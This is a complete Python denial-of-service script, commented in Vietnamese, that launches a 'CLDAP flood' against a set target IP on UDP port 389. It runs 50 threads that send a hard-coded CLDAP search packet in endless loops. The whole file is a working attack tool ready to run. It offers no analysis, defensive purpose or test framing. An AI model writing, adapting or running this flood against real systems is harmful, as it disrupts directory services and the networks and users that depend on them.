import socket
import time
import threading

# --- CẤU HÌNH ---
TARGET_IP = '192.168.100.10'
TARGET_PORT = 389
NUM_THREADS = 50 # Số luồng

# Gói tin CLDAP Ping (Hex)
CLDAP_PAYLOAD = bytes.fromhex("3025020101632004000a01000a0100020100020100010100870b6f626a656374636c6173733000")

def udp_flood(thread_id):
    print(f"[Thread {thread_id}] Bắt đầu flood UDP...")
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        try:
            # Gửi liên tục, không cần chờ phản hồi (Fire and Forget)
            sock.sendto(CLDAP_PAYLOAD, (TARGET_IP, TARGET_PORT))
            # time.sleep(0.01) # Bỏ comment nếu muốn giảm tốc độ
        except Exception as e:
            print(e)
            break

def main():
    print(f"Tấn công CLDAP Flood vào {TARGET_IP}...")
    threads = []
    for i in range(NUM_THREADS):
        t = threading.Thread(target=udp_flood, args=(i,))
        t.daemon = True
        t.start()
        threads.append(t)
    
    # Giữ script chạy
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("Dừng.")

if __name__ == "__main__":
    main()
